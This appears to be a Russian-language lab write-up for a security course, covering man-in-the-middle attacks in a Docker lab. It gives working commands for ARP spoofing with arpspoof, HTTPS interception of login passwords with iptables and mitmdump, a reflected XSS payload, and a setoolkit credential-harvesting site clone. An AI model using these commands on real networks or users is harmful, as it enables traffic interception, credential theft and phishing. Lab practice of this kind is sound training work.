# Лабораторная 2 — MITM-атака

Среда разворачивается через `docker compose up -d`.
- **attacker** (10.0.0.3) — Kali Linux
- **victim** (10.0.0.4) — Alpine с curl
- **gateway** (10.0.0.2) — Уязвимый веб-сервер (HTTP/HTTPS)

---

## 2.1 Отравление ARP-кэша (arpspoof)
Заставляем `victim` думать, что мы (`attacker`) — это `gateway`.

**Запуск в attacker:**
```bash
arpspoof -i eth0 -t 10.0.0.4 10.0.0.2
```

**Пруф:** [ARP-кэш до и после](./proof/2.1-arpspoof.txt)

---

## 2.2 Перехват HTTPS-трафика (mitmproxy)
Перенаправляем трафик на mitmproxy для расшифровки SSL и перехвата паролей.

**Запуск в attacker:**
```bash
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 8080
mitmdump --mode transparent --showhost --ssl-insecure --flow-detail 3
```

**Генерация трафика (victim):**
```bash
curl -k -X POST -d "username=admin&password=secretpassword123" https://10.0.0.2/login.php
```

**Пруф:** [Лог mitmproxy с перехваченным паролем](./proof/2.2-mitmproxy.txt)

---

## 2.3 XSS-атака
На сервере `gateway` поднят скрипт `login.php`, уязвимый к Reflected XSS.

**Запрос:**
```bash
curl -s "http://10.0.0.2/login.php?error=<script>alert('XSS')</script>"
```

**Пруф:** [HTML с внедренным скриптом](./proof/2.3-xss.txt)

---

## 2.4 Фишинг (setoolkit)
Клонирование страницы авторизации для сбора учетных данных.

**Запуск в attacker:**
```bash
setoolkit
# Выбираем: 1 (Social-Engineering Attacks) -> 2 (Website Attack Vectors) -> 3 (Credential Harvester) -> 2 (Site Cloner)
# IP для возврата: 10.0.0.3
# URL для клонирования: http://10.0.0.2/login.php
```

**Генерация трафика (victim):**
```bash
curl -X POST -d "username=phished_user&password=phished_password" http://10.0.0.3/login.php
```

**Пруф:** [Лог setoolkit с перехваченными кредами](./proof/2.4-set.txt)